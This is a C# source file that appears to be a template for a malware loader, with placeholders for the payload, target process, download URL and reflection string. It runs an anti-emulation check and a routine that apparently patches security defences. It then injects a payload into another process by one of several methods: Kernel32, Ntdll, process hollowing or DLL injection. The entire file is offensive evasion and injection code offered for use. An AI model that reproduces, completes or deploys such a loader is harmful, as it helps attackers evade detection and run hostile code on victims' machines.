using System;
using System.Runtime.InteropServices;
using System.Diagnostics;
using System.Collections.Generic;

namespace Injection
{
    [ComVisible(true)]
    public class Program
    {
        public Program()
        {
            run();
        }
        static void Main(string[] args)
        {
            Program program = new Program();
        }
        public void run()
        {
            if (!AntiEmulation.BurnEmulatorWithPrimes())
            {
                return;
            }
            PatchEngine.PatchAll();
            {payload}
            string InjectionProcessName = "{InjectionProcessName}";
            string InjectionMethod = "{InjectionMethod}"; // Replace with your injection method
            string DownloadUrl = "{DownloadUrl}";
            string PayloadName = "{PayloadName}";
            string PayloadType = "{PayloadType}";
            string PayloadReflectionString = "{PayloadReflectionString}";
            IInjectionStrategy injector = null;
            if (InjectionMethod == "Kernel32")
            {
                Console.WriteLine("[*] Using Kernel32 injection method.");
                injector = new ProgramKernel32();
            } else if (InjectionMethod == "Ntdll")
            {
                Console.WriteLine("[*] Using Ntdll injection method.");
                injector = new ProgramNtdll();
            }
            else if (InjectionMethod == "ProcessHollow")
            {
                Console.WriteLine("[*] Using ProcessHollow injection method.");
                injector = new ProgramProcessHollow();
            }
            else if (InjectionMethod == "DllInjection")
            {
                Console.WriteLine("[*] Using DllInjection injection method.");
                injector = new ProgramDllInjection();
            }
            else
            {
                Console.WriteLine("Invalid injection method specified.");
                return;
            }
            if (injector != null)
            {
                Console.WriteLine("[*] Injecting payload...");
                if (!string.IsNullOrEmpty(InjectionProcessName) && !InjectionProcessName.Contains("InjectionProcessName"))
                {
                    injector.SetProcessName(InjectionProcessName);
                }
                if (!string.IsNullOrEmpty(DownloadUrl) && !DownloadUrl.Contains("DownloadUrl"))
                {
                    injector.SetDownloadUrl(DownloadUrl);
                }
                if (!string.IsNullOrEmpty(PayloadName) && !PayloadName.Contains("PayloadName"))
                {
                    injector.SetPayloadName(PayloadName);
                }
                if (!string.IsNullOrEmpty(PayloadType) && !PayloadType.Contains("PayloadType"))
                {
                    injector.SetPayloadType(PayloadType);
                }
                if (!string.IsNullOrEmpty(PayloadReflectionString) && !PayloadReflectionString.Contains("PayloadReflectionString"))
                {
                    injector.SetPayloadReflectionString(PayloadReflectionString);
                }
                injector.Inject(payload);
                injector.run();
            }            
        }
    }
}